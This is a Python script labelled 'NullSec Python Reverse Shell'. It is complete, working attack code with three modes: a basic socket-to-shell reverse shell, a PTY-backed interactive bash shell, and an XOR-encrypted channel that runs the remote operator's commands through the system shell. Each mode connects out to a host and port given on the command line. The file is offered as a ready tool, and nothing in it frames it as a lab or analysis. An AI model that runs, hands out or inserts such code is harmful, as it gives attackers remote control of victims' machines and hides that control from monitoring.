#!/usr/bin/env python3
"""
NullSec Python Reverse Shell
Full-featured reverse shell with PTY support
"""

import socket
import subprocess
import os
import sys
import pty
import select
import termios
import struct
import fcntl

def reverse_shell(host, port):
    """Basic reverse shell"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    subprocess.call(["/bin/sh", "-i"])

def pty_reverse_shell(host, port):
    """PTY-enabled reverse shell for full terminal"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))
    
    master, slave = pty.openpty()
    
    pid = os.fork()
    if pid == 0:
        # Child process
        os.setsid()
        os.dup2(slave, 0)
        os.dup2(slave, 1)
        os.dup2(slave, 2)
        os.close(master)
        os.close(slave)
        os.execv("/bin/bash", ["/bin/bash", "-i"])
    else:
        # Parent process
        os.close(slave)
        while True:
            r, _, _ = select.select([s, master], [], [])
            if s in r:
                data = s.recv(1024)
                if not data:
                    break
                os.write(master, data)
            if master in r:
                data = os.read(master, 1024)
                if not data:
                    break
                s.send(data)

def encrypted_reverse_shell(host, port, key):
    """XOR encrypted reverse shell"""
    import base64
    
    def xor_crypt(data, key):
        return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])
    
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))
    
    key_bytes = key.encode()
    
    while True:
        # Receive encrypted command
        enc_cmd = s.recv(4096)
        if not enc_cmd:
            break
        
        cmd = xor_crypt(enc_cmd, key_bytes).decode()
        
        if cmd.strip().lower() == "exit":
            break
        
        try:
            output = subprocess.check_output(
                cmd, shell=True, stderr=subprocess.STDOUT
            )
        except subprocess.CalledProcessError as e:
            output = e.output
        
        # Send encrypted output
        enc_output = xor_crypt(output, key_bytes)
        s.send(enc_output)
    
    s.close()

if __name__ == "__main__":
    # Configuration
    LHOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    LPORT = int(sys.argv[2]) if len(sys.argv) > 2 else 4444
    MODE = sys.argv[3] if len(sys.argv) > 3 else "basic"
    
    if MODE == "pty":
        pty_reverse_shell(LHOST, LPORT)
    elif MODE == "encrypted":
        KEY = sys.argv[4] if len(sys.argv) > 4 else "nullsec"
        encrypted_reverse_shell(LHOST, LPORT, KEY)
    else:
        reverse_shell(LHOST, LPORT)
